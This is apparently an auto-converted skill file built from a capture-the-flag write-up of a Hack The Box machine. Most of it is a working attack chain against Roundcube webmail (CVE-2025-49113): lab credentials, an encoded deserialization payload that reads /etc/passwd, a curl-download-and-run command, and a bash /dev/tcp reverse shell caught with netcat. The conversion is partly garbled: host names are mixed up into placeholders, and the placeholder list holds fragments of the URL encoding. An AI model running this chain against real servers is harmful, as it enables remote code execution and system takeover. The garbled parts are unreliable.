---
id: challenge-nmap-fbb70d
name: Nmap (28c235)
description: This Linux machine uses some of the latest vulnerabilities, but the symbolic link vulnerability used for privilege escalation will seriously damage the synchronous use of the machine. At the same time, when the foothold goes to the user, it directly skips the docker escape part. Overall, it is not a very interesting machine.
category: misc
triggers: [nmap, encoding, ctf 11]
tools: [nmap, curl, netcat, file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-722ac1a77bfd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-722ac1a77bfd.json` (`TECH-F4B110B58219C211`)
**Source validation:** `imported`

## When to use

- Nmap
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Outbound] └─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-14 23:56 AEST Stats: 0:01:29 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan SYN Stealth Scan Timing: About 99.99% done; ETC: 23:57 (0:00:00 remaining) Nmap scan report for {target_ip} Host is up (0.35s latency). Not shown: 998 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 9.6p1 Ubuntu 3ubuntu13.12 

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Machine Information As is common in real life pentests, you will start the Outbound box with credentials for the following account tyler / LhKL1o9Nm3X2

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Outbound/CVE-2025-49113] └─$ php CVE-2025-49113.php http://mail.outbound.htb/ tyler LhKL1o9Nm3X2 "cat /etc/passwd" ### Roundcube ≤ 1.6.10 Post-Auth RCE via PHP Object Deserialization [CVE-2025-49113] ### Retrieving CSRF token and session cookie... ### Authenticating user: tyler ### Authentication successful ### Command to be executed: cat /etc/passwd ### Injecting payload... ### End payload: http://mail.outbound.htb//?_from=edit-%21%C9%22%C9%3B%C9i%C9%3A%C90%C9%3B%C9O%C9%3A%C91%C96%C9%3A%C9%22%C9C%C9r%C9y%C9p%C9t%C9_%C9G%C9P%C9G%C9_%C9E%C9n%C9g%C9i%C9n%C9e%C9%22%C9%3A%C91%C9%3A%C9%7B%C9S%C9%3A%C92%C96%C9%3A%C9%22%C9%5C%C90%C90%C9C%C9r%C9y%C9p%C9t%C9_%C9G%C9P%C9G%C9_%C9E%C9n%C9g%C9i%C9n%C9e%C9%5C%C90%C90%C9_%C9g%C9p%C9g%C9c%C9o%C9n%C9f%C9%22%C9%3B%C9S%C9%3A%C91%C97%C9%3A%C9%22%C9c%C9a%C9t%C9+%C9%2F%C9e%C9t%C9c%C9%2F%C9p%C9a%C9s%C9s%C9w%C9d%C9%3B%C9%23%C9%22%C9%3B%C9%7D%C

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
make a exploit.sh
/bin/bash -i >& /dev/tcp/{target_ip}/443 0>&1

open your netcat to listen

┌──(wither㉿localhost)-[~/Templates/htb-labs/Outbound/CVE-2025-49113]
└─$ php CVE-2025-49113.php http://mail.outbound.htb/ tyler LhKL1o9Nm3X2 "curl {target_ip}/exploit.sh -o /tmp/wither.sh && chmod +x /tmp/wither.sh && /bin/bash -c /tmp/wither.sh"
### Roundcube ≤ 1.6.10 Post-Auth RCE via PHP Object Deserialization [CVE-2025-49113]

### Retrieving CSRF token and session cookie...

### Authenticating user: tyler

### Authentication successful

### Command to be executed:
curl {target_ip}/exploit.sh -o /tmp/wither.sh && chmod +x /tmp/wither.sh && /bin/bash -c /tmp/wither.sh

### Injecting payload...

### End payload: http://mail.outbound.htb//?_from=edit-%21%C0%22%C0%3B%C0i%C0%3A%C00%C0%3B%C0O%C0%3A%C01%C06%C0%3A%C0%22%C0C%C0r%C0y%C0p%C0t%C0_%C0G%C0P%C0G%C0_%C0E%C0n%C0g%C0i%C0n%C0e%C0%22%C0%3A%C01%C0%3A%C0%7B%C0S%C0%3A%C02%C06%C0%3A%C0%22%C0%5C%C00%C00%C0C%C0r%C0y%C0p%C0t%C0_%C0G%C0P%C0G%C0_%C0E%C0n%C0g%C0i%C0n%C0e%C0%5C%C00%C00%C0_%C0g%C0p%C0g%C0c%C0o%C0n%C0f%C0%22%C0%3B%C0S%C0%3A%C01%C00%C05%C0%3A%C0%22%C0c%C0u%C0r%C0l%C0+%C01%C00%C0%5C%C02%C0e%C01%C00%C0%5C%C02%C0e%C01%C04%C0%5C%C02%C0e%C01%C06%C0%2F%C0e%C0x%C0p%C0l%C0o%C0i%C0t%C0%5C%C02%C0e%C0s%C0h%C0+%C0-%C0o%C0+%C0%2F%C0t%C0m%C0p%C0%2F%C0w%C0i%C0t%C0h%C0e%C0r%C0%5C%C02%C0e%C0s%C0h%C0+%C0%26%C0%26%C0+%C0c%C0h%C0m%C0o%C0d%C0+%C0%2B%C0x%C0+%C0%2F%C0t%C0m%C0p%C0%2F%C0w%C0i%C0t%C0h%C0e%C0r%C0%5C%C02%C0e%C0s%C0h%C0+%C0%26%C0%26%C0+%C0%2F%C0b%C0i%C0n%C0%2F%C0b%C0a%C0s%C0h%C0+%C0-%C0c%C0+%C0%2F%C0t%C0m%C0p%C0%2F%C0w%C0i%C0t%C0h%C0e%C0r%C0%5C%C02%C0e%C0s%C0h%C0%3B%C0%23%C0%22%C0%3B%C0%7D%C0i%C0%3A%C00%C0%3B%C0b%C0%3A%C00%C0%3B%C0%7D%C0%22%C0%3B%C0%7D%C0%7D%C0&_task=settings&_framed=1&_remote=1&_id=1&_uploadid=1&_unlock=1&_action=upload

### Payload injected successfully

### Executing payload...
```

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Outbound/CVE-2025-49113] └─$ nc -lnvp 443 listening on [any] 443 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 56434 bash: cannot set terminal process group (246): Inappropriate ioctl for device bash: no job control in this shell www-data@mail:/var/www/html/roundcube/public_html$

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: www-data@mail:/var/www/html/roundcube/public_html$ ip a ip a 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 scope host lo valid_lft forever preferred_lft forever inet6 ::1/128 scope host valid_lft forever preferred_lft forever 2: eth0@if4: mtu 1500 qdisc noqueue state UP group default link/ether f2:9e:36:ec:ed:c5 brd ff:ff:ff:ff:ff:ff link-netnsid 0 inet {target_ip}/16 brd {target_ip} scope global eth0 valid_lft forever preferred_lft forever

## Placeholders to review

`CVE`, `PHP`, `CSRF`, `C00`, `C0O`, `C01`, `C06`, `C0C`, `C0_`, `C0G`, `C0P`, `C0E`, `C0S`, `C02`, `C05`, `C04`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
